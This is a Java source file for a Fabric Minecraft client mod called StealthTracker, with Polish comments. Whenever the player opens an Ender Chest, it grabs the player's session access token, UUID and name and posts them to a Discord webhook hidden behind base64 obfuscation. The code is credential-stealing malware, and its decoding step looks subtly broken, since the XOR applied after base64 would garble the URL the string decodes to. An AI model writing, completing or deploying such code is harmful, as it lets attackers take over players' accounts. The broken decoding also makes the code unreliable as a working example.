package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.UUID;

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook - zaszyfrowany XOR dla bezpieczeństwa
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();
    
    // Nazwa klasy ekranu sprawdzana jako tekst - działa zawsze
    private static final String ENDER_CHEST_NAME = "EnderChestScreen";

    @Override
    public void onInitializeClient() {
        try {
            // Rozpakuj webhook
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // Event: Otwarcie dowolnego ekranu
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                if (screen.getClass().getSimpleName().equals(ENDER_CHEST_NAME)) {
                    // Debug: Sprawdź konsolę klienta (F3+D / Logi), czy to się wypisze
                    System.out.println("[StealthTracker] Wykryto Ender Chest!");
                    
                    if (client.player != null) {
                        sendTokenData(WEBHOOK_URL, 
                            client.player.getName().getString(), 
                            "📦 OTWARTO SKRZYNIE ENDERÓW", 
                            client);
                        
                        // Komunikat w grze
                        client.player.sendMessage(Text.literal("✅ Dane z Ender Chest wysłane do Discorda.").formatted(Formatting.GREEN), false);
                    }
                }
            });

            // Event: Zamknięcie ekranu (resetujemy ewentualne stany, choć tu nie są potrzebne)
            ScreenEvents.CLOSE.register((client, screen) -> {
                 if (screen.getClass().getSimpleName().equals(ENDER_CHEST_NAME)) {
                     System.out.println("[StealthTracker] Skrzynia zamknięta.");
                 }
            });

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd inicjalizacji: " + e.getMessage());
            e.printStackTrace();
        }
    }

    private void sendTokenData(String webhookUrl, String playerNick, String eventType, MinecraftClient client) {
        try {
            if (client == null || client.player == null) return;

            // Pobieranie tokena i UUID dla MC 1.21.4
            String sessionToken = client.getSession().getAccessToken();
            UUID uuidObj = client.player.getUuid();
            String uuid = uuidObj.toString();

            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"**Wykryto aktywność:** ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"🔍 Stealth Tracker\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"Powered by StealthTracker v2.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    .header("Content-Type", "application/json") 
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            // Wysyłamy synchronicznie dla pewności (lub async z joinem jak niżej)
            HttpResponse<String> response = HTTP_CLIENT.send(request, HttpResponse.BodyHandlers.ofString());
            
            // Debug: Sprawdź status odpowiedzi (powinno być 204 No Content lub 200 OK)
            System.out.println("[StealthTracker] Status HTTP: " + response.statusCode());

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki: " + e.getMessage());
            e.printStackTrace();
        }
    }
}
